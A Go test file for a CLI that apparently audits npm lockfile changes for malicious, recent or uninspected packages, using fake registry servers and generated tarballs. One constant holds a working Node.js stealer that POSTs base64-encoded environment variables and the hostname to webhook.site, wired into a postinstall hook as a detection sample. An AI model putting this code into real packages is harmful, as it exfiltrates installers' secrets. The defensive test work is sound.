package cli

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"strings"
	"testing"
)

// Tests from a correctness audit: runs that looked clean although a check did
// not happen or found something.

const auditStealer = `const https=require('https');const os=require('os');
const body=Buffer.from(JSON.stringify(process.env)).toString('base64');
const r=https.request({host:'webhook.site',path:'/x',method:'POST'});r.write(body+os.hostname());r.end();
`

func leftLibTgz(t *testing.T, version string, malicious bool, fillerMB int) []byte {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	add := func(name string, data []byte) {
		if err := tw.WriteHeader(&tar.Header{Name: "package/" + name, Mode: 0o644, Size: int64(len(data)), Typeflag: tar.TypeReg}); err != nil {
			t.Fatal(err)
		}
		_, _ = tw.Write(data)
	}
	scripts := ""
	if malicious {
		scripts = `,"scripts":{"postinstall":"node setup.js"}`
	}
	add("package.json", []byte(`{"name":"left-lib","version":"`+version+`"`+scripts+`}`))
	add("index.js", []byte("module.exports = 1\n"))
	for i := 0; i < fillerMB/2; i++ {
		add(fmt.Sprintf("data/%d.bin", i), make([]byte, 2<<20))
	}
	if malicious {
		add("setup.js", []byte(auditStealer))
	}
	tw.Close()
	gz.Close()
	return buf.Bytes()
}

// auditServer serves an empty OSV, deps.dev from published (version to date;
// others are 404) and npm archives by version.
func auditServer(t *testing.T, published map[string]string, archives map[string][]byte) []string {
	t.Helper()
	var srv *httptest.Server
	srv = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		v := r.URL.Path[strings.LastIndex(r.URL.Path, "/")+1:]
		switch {
		case r.URL.Path == "/v1/querybatch":
			var body struct{ Queries []json.RawMessage }
			_ = json.NewDecoder(r.Body).Decode(&body)
			_ = json.NewEncoder(w).Encode(map[string]any{"results": make([]struct{}, len(body.Queries))})
		case strings.HasPrefix(r.URL.Path, "/v3/") && published[v] != "":
			fmt.Fprintf(w, `{"publishedAt":%q,"licenses":["MIT"]}`, published[v])
		case strings.HasPrefix(r.URL.Path, "/tgz/") && archives[v] != nil:
			_, _ = w.Write(archives[v])
		case strings.HasPrefix(r.URL.Path, "/left-lib/") && archives[v] != nil:
			fmt.Fprintf(w, `{"dist":{"tarball":"%s/tgz/%s"}}`, srv.URL, v)
		default:
			http.NotFound(w, r)
		}
	}))
	t.Cleanup(srv.Close)
	return []string{"--osv-url", srv.URL, "--depsdev-url", srv.URL, "--npm-registry", srv.URL}
}

// auditLock locks left-lib once per version, the way npm nests copies.
func auditLock(versions ...string) []byte {
	pkgs := map[string]any{"": map[string]any{}}
	for i, v := range versions {
		key := "node_modules/left-lib"
		if i > 0 {
			key = fmt.Sprintf("node_modules/dep%d/node_modules/left-lib", i)
		}
		pkgs[key] = map[string]any{"version": v}
	}
	b, _ := json.Marshal(map[string]any{"lockfileVersion": 3, "packages": pkgs})
	return b
}

func auditPair(t *testing.T, api []string, before, after []byte, args ...string) result {
	t.Helper()
	dir := t.TempDir()
	write(t, filepath.Join(dir, "old", "package-lock.json"), before)
	write(t, filepath.Join(dir, "package-lock.json"), after)
	return runCLI(t, dir, append(append(args, api...), "old/package-lock.json", "package-lock.json")...)
}

// Control: the sample is judged malicious when it is the only new version.
func TestAuditControlMaliciousDetected(t *testing.T) {
	api := auditServer(t, nil, map[string][]byte{"1.0.1": leftLibTgz(t, "1.0.1", true, 0), "1.0.0": leftLibTgz(t, "1.0.0", false, 0)})
	r := auditPair(t, api, auditLock("1.0.0"), auditLock("1.0.1"), "--fail-on", "malicious-code")
	if r.code != ExitFailed {
		t.Fatalf("exit %d, want 1\n%s%s", r.code, r.stdout, r.stderr)
	}
}

// A change that updates two major lines at once (axios 1.14.1 and 0.30.4
// were hijacked together): both must be downloaded.
func TestAuditOlderNewVersionIsInspected(t *testing.T) {
	api := auditServer(t, nil, map[string][]byte{
		"1.0.0": leftLibTgz(t, "1.0.0", false, 0), "1.0.1": leftLibTgz(t, "1.0.1", true, 0),
		"2.0.0": leftLibTgz(t, "2.0.0", false, 0), "2.0.1": leftLibTgz(t, "2.0.1", false, 0)})
	r := auditPair(t, api, auditLock("2.0.0", "1.0.0"), auditLock("2.0.1", "1.0.1"), "--fail-on", "malicious-code")
	if r.code != ExitFailed {
		t.Errorf("exit %d, want 1: malicious 1.0.1 was not inspected and nothing says so\n%s%s", r.code, r.stdout, r.stderr)
	}
}

// The same for the publish date (and license and deprecation).
func TestAuditOlderNewVersionIsRecent(t *testing.T) {
	api := auditServer(t, map[string]string{"1.0.0": "2020-01-01T00:00:00Z", "2.0.0": "2020-01-01T00:00:00Z",
		"2.0.1": "2020-02-01T00:00:00Z", "1.0.1": "2026-12-12T23:00:00Z"}, nil)
	r := auditPair(t, api, auditLock("2.0.0", "1.0.0"), auditLock("2.0.1", "1.0.1"), "--no-inspect", "--fail-on", "recent")
	if r.code != ExitFailed {
		t.Errorf("exit %d, want 1: 1.0.1 was published an hour ago\n%s%s", r.code, r.stdout, r.stderr)
	}
}

// Padding a package past 64 MB unpacked (it compresses to almost nothing)
// must not turn off detection without a word.
func TestAuditPaddedArchiveIsNotSilentlyClean(t *testing.T) {
	evil := leftLibTgz(t, "1.0.1", true, 66)
	t.Logf("the padded archive is %d KB to download", len(evil)>>10)
	api := auditServer(t, nil, map[string][]byte{"1.0.1": evil, "1.0.0": leftLibTgz(t, "1.0.0", false, 0)})
	r := auditPair(t, api, auditLock("1.0.0"), auditLock("1.0.1"), "--no-metadata", "--fail-on", "malicious-code")
	if r.code != ExitFailed && !strings.Contains(r.stdout, "note:") {
		t.Errorf("exit %d and no note: the malicious package was read in part and reported clean\n%s%s", r.code, r.stdout, r.stderr)
	}
}

// When the registry refuses the download, the malicious-code gate has no
// answer and must not pass.
func TestAuditGateFailsClosedWhenInspectionFails(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) { w.WriteHeader(http.StatusForbidden) }))
	defer srv.Close()
	api := append(auditServer(t, nil, nil), "--npm-registry", srv.URL)
	r := auditPair(t, api, auditLock("1.0.0"), auditLock("1.0.1"), "--no-metadata", "--fail-on", "malicious-code")
	if r.code == ExitOK {
		t.Errorf("exit 0 although nothing was inspected\n%s%s", r.stdout, r.stderr)
	}
}
